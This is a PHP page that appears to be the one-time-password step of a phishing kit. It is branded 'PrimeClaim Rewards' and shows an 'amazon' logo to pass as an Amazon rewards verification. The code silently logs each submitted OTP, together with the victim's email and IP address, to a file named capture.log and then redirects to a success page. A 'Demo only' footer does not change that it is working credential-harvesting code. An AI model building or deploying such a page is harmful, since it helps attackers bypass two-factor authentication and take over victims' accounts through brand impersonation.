<?php
session_start();
if (!isset($_SESSION['email'])) { header("Location: index.php"); exit; }

if ($_SERVER["REQUEST_METHOD"] == "POST") {
    $otp = $_POST['otp'] ?? 'N/A';

    $log = date('Y-m-d H:i:s') . " | STEP2 | OTP: $otp | Email: " . $_SESSION['email'] . " | IP: " . $_SERVER['REMOTE_ADDR'] . "\n";
    @file_put_contents('logs/capture.log', $log, FILE_APPEND);

    session_destroy();
    header("Location: success.php");
    exit;
}
?>

<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>PrimeClaim Rewards - OTP</title>
    <style> /* copy from index.php */ </style>
</head>
<body>
    <div class="container">
        <div class="logo">amazon</div>
        <h1>OTP Verification</h1>
        <p>Enter the code sent to your email.</p>

        <form method="POST">
            <input type="text" name="otp" placeholder="Enter OTP" required maxlength="6">
            <button type="submit">Verify OTP</button>
        </form>

        <div class="footer">Demo only – no real OTP sent.</div>
    </div>
</body>
</html>